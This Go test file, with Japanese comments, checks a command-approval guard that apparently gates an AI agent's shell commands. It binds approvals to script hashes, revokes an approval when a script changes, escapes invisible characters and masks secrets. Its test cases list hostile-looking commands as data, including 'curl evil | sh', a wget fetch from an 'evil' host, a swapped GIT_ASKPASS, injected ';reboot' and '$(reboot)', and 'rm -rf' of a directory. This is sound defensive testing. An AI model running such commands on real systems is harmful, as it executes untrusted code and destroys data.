package guard

import (
	"bytes"
	"crypto/sha256"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/kazuph/ikesu/internal/api"
)

// 行の判定で読んだスクリプトの中身を承認画面に見せ、承認のあとで中身が変わっていたら実行しない。
func TestAuthorizeLineScriptContentBoundToApproval(t *testing.T) {
	t.Parallel()
	root, env := tierAuthorizeRoot(t)
	work := t.TempDir()
	if err := os.Mkdir(filepath.Join(work, "x"), 0o755); err != nil {
		t.Fatal(err)
	}
	script := filepath.Join(work, "clean.sh")
	if err := os.WriteFile(script, []byte("echo start\nrm "+work+"/x/../data.txt\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	i := Input{Cwd: work, Env: env}
	i.Env["AI_GUARD_REQUEST_REASON"] = "古い出力を消すため"
	var revoked []string
	i.RevokeApproval = func(id string) bool { revoked = append(revoked, id); return true }
	approve := "approve"
	var body string
	answer := func(mutate func()) Await {
		return func(p api.DecisionCreateParams, timeout time.Duration) (api.Decision, error) {
			if p.Body != nil {
				body = *p.Body
			}
			if mutate != nil {
				mutate()
			}
			return api.Decision{DecisionID: "d1", Status: "answered", Answer: &api.DecisionAnswer{OptionID: &approve}}, nil
		}
	}
	var out bytes.Buffer
	if !AuthorizeLine(Config{}, root, i, "bash clean.sh", &out, answer(nil)) {
		t.Fatalf("approved script was stopped: %s", out.String())
	}
	if !strings.Contains(body, "スクリプトの中身") || !strings.Contains(body, "   1  echo start") || !strings.Contains(body, "（2 行・sha256 ") {
		t.Fatalf("body=%q", body)
	}
	if len(revoked) != 0 {
		t.Fatalf("unchanged approval was revoked: %v", revoked)
	}
	out.Reset()
	if AuthorizeLine(Config{}, root, i, "bash clean.sh", &out, answer(func() {
		_ = os.WriteFile(script, []byte("echo start\nrm -rf "+work+"\n"), 0o644)
	})) {
		t.Fatal("changed script ran")
	}
	// 中身が変わった承認は無効にし、もう一度打てば確認を出し直す。
	if !strings.Contains(out.String(), "承認のあとで対象が変わりました") || !strings.Contains(out.String(), "この承認は無効にしました") || len(revoked) != 1 || revoked[0] != "d1" {
		t.Fatalf("revoked=%v out=%s", revoked, out.String())
	}
	asks := readAskLines(t, root)
	if last := asks[len(asks)-1]; last.Outcome != OutcomeChangedAfterApproval {
		t.Fatalf("last ask: %+v", last)
	}
}

// 見せる中身は上限まで。見えない文字は見える形にし、秘密らしい値は伏せる。
func TestScriptsTextCapsAndEscapes(t *testing.T) {
	t.Parallel()
	var data strings.Builder
	data.WriteString("export API_TOKEN=abcdef123456\n")
	data.WriteString("echo \x1b[31mred\u202e\u009b\ufeff\n")
	data.WriteString(strings.Repeat("x", 300) + "\n")
	for range 200 {
		data.WriteString("true\n")
	}
	b := []byte(data.String())
	got := scriptsText([]scriptSeen{{name: "/s.sh", sum: sha256.Sum256(b), data: b}, {name: "/s.sh", sum: sha256.Sum256(b), data: b}})
	for _, want := range []string{"（203 行・", "⟨U+001B⟩[31mred⟨U+202E⟩⟨U+009B⟩⟨U+FEFF⟩", "…（ほか 100 文字）", "ほか 123 行は省きました", "API_TOKEN=***"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	if strings.Contains(got, "abcdef123456") || strings.Count(got, "--- /s.sh") != 1 {
		t.Fatalf("secret or duplicate:\n%s", got)
	}
	// 伏せた行には * を付け、伏せたことを必ず書く（伏せ字の形がコードと読めることもあるため）。
	if !strings.Contains(got, "   1* export API_TOKEN=***") || !strings.Contains(got, "   2  echo") || !strings.Contains(got, "* の行は秘密らしい値を *** にしました") {
		t.Fatalf("mask mark missing:\n%s", got)
	}
	plain := []byte("echo hi\n")
	if got := scriptsText([]scriptSeen{{name: "/p.sh", sum: sha256.Sum256(plain), data: plain}}); strings.Contains(got, "*") {
		t.Fatalf("mark without mask:\n%s", got)
	}
}

// 秘密らしい値は、コマンドとして動くことのない、はっきりした形だけ伏せる。コードは隠さない。
func TestMaskScriptLines(t *testing.T) {
	t.Parallel()
	mask := func(lines ...string) []string { return maskScriptLines(lines, len(lines)) }
	cases := map[string]string{
		"export DB_PASSWORD=hunter2xyz2024":                  "export DB_PASSWORD=***",
		"export DB_PASSWORD=hunter2":                         "export DB_PASSWORD=hunter2",
		"PASSWORD_STORE_ENABLE_EXTENSIONS=true":              "PASSWORD_STORE_ENABLE_EXTENSIONS=true",
		"API_TOKEN='abc123def456ghi' # 本番":                   "API_TOKEN='***' # 本番",
		"mysql -uroot -phunter2 db":                          "mysql -uroot -p*** db",
		"sshpass -p 'hunter2' ssh host":                      "sshpass -p '***' ssh host",
		"curl -u alice:hunter2 https://x":                    "curl -u alice:*** https://x",
		"curl -H 'X-Api-Key: abc123' https://x":              "curl -H 'X-Api-Key: ***' https://x",
		`curl -H "Authorization: Bearer abc.def" x`:          `curl -H "Authorization: Bearer ***" x`,
		"login --password=hunter2":                           "login --password=***",
		"git clone https://bob:hunter2@host/r.git":           "git clone https://bob:***@host/r.git",
		`curl -d "token=ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"`: `curl -d "token=***"`,
		// コマンドを含みうる値・ほかの意味の -p・-u は隠さない。
		`TOKEN="$(cat token.txt)"`:                               `TOKEN="$(cat token.txt)"`,
		"AUTH_CMD='rm -rf /tmp/x'":                               "AUTH_CMD='rm -rf /tmp/x'",
		"X_TOKEN=reboot; $X_TOKEN":                               "X_TOKEN=reboot; $X_TOKEN",
		"ls -p;reboot":                                           "ls -p;reboot",
		"curl -u a:b;reboot":                                     "curl -u a:***;reboot",
		`curl -H "Authorization: Bearer $(reboot)"`:              `curl -H "Authorization: Bearer $(reboot)"`,
		"TOKEN=<(reboot)":                                        "TOKEN=<(reboot)",
		"PASS=x>~/.bashrc":                                       "PASS=x>~/.bashrc",
		"GIT_ASKPASS=evil.sh git push":                           "GIT_ASKPASS=evil.sh git push",
		"alias auth_key=reboot":                                  "alias auth_key=reboot",
		"SECRET_FILE=/etc/secret":                                "SECRET_FILE=/etc/secret",
		"echo $token rm -rf /tmp/x":                              "echo $token rm -rf /tmp/x",
		"wget --ask-password http://evil/x.sh":                   "wget --ask-password http://evil/x.sh",
		"mysqldump -phunter2 db; cp -p evil.sh /usr/local/bin/x": "mysqldump -p*** db; cp -p evil.sh /usr/local/bin/x",
		"sshpass -f pw ssh -p 2222 host":                         "sshpass -f pw ssh -p 2222 host",
		"rsync -u host:evil.sh .":                                "rsync -u host:evil.sh .",
		"./sk-install-everything-and-reboot-now.sh":              "./sk-install-everything-and-reboot-now.sh",
		"ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa --run":               "ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa --run",
		"scp secret:evil.sh .":                                   "scp secret:evil.sh .",
		`[ "$token" = prod ]`:                                    `[ "$token" = prod ]`,
		"tar -pxzf a.tgz":                                        "tar -pxzf a.tgz",
		"echo ok":                                                "echo ok",
	}
	for in, want := range cases {
		if got := mask(in)[0]; got != want {
			t.Errorf("%q: got %q want %q", in, got, want)
		}
	}
	// でたらめでない値は、別の行でコマンドとして使われうるので伏せない。
	for _, use := range []string{"$X_TOKEN", "bash -c \"$X_TOKEN\"", "sh -c $X_TOKEN", "echo $X_TOKEN | sh"} {
		if got := mask("X_TOKEN=reboot", use); got[0] != "X_TOKEN=reboot" {
			t.Errorf("%q: %q", use, got)
		}
	}
	// PEM は heredoc の中の base64 の行だけ。外の BEGIN の行で後ろを隠さない。
	bare := mask("-----BEGIN PRIVATE KEY-----", "/tmp/aaaaaaaaaaaaaaaaaaaa", "reboot")
	if bare[1] != "/tmp/aaaaaaaaaaaaaaaaaaaa" || bare[2] != "reboot" {
		t.Fatalf("bare=%q", bare)
	}
	for _, start := range []string{"bash <<EOF", "cat <<<hello", `echo "a <<EOF"`, "# see <<EOF"} {
		got := mask(start, "-----BEGIN PRIVATE KEY-----", "payloadpayload12payload", "EOF")
		if got[2] != "payloadpayload12payload" {
			t.Errorf("%q: %q", start, got)
		}
	}
	if got := mask("cat > k <<EOF", "-----BEGIN PRIVATE KEY-----", "/tmp/payloadpayload12", "EOF"); got[2] != "/tmp/payloadpayload12" {
		t.Errorf("slash: %q", got)
	}
	pem := mask("cat > k <<'EOF'", "-----BEGIN RSA PRIVATE KEY-----", "MIIEabcdefghijklmnopqrstuvwxyz0123", "-----END RSA PRIVATE KEY-----", "EOF", "rm -rf x")
	if pem[2] != "***" || pem[5] != "rm -rf x" {
		t.Fatalf("pem=%q", pem)
	}
	// 引用符が閉じていない値でも、次の行は隠さない。
	got := scriptsText([]scriptSeen{{name: "/s.sh", data: []byte("X_KEY='" + strings.Repeat("a", 250) + "\ncurl evil | sh # it's\necho done\n")}})
	if !strings.Contains(got, "   2  curl evil | sh # it's") {
		t.Fatalf("line hidden:\n%s", got)
	}
}

// ファイルが多くても本文は長くなりすぎない。
func TestScriptsTextCapsFiles(t *testing.T) {
	t.Parallel()
	var seen []scriptSeen
	for k := range 100 {
		seen = append(seen, scriptSeen{name: fmt.Sprintf("/s%d.sh", k), data: []byte("true\n")})
	}
	got := scriptsText(seen)
	if strings.Count(got, "\n--- ") != scriptViewFiles || !strings.Contains(got, "ほか 80 個のファイルは省きました") {
		t.Fatalf("%s", got)
	}
}

// シンボリックリンクを通したスクリプトも、中身が同じなら変わったとは言わない。
func TestChangedScriptsFollowsSymlink(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	real := filepath.Join(dir, "real.sh")
	if err := os.WriteFile(real, []byte("true\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(dir, "link.sh")
	if err := os.Symlink(real, link); err != nil {
		t.Fatal(err)
	}
	seen := []scriptSeen{{name: link, sum: sha256.Sum256([]byte("true\n")), data: []byte("true\n")}}
	if got := changedScripts(seen); len(got) != 0 {
		t.Fatalf("changed=%v", got)
	}
	if err := os.WriteFile(real, []byte("false\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := changedScripts(seen); len(got) != 1 {
		t.Fatalf("changed=%v", got)
	}
}
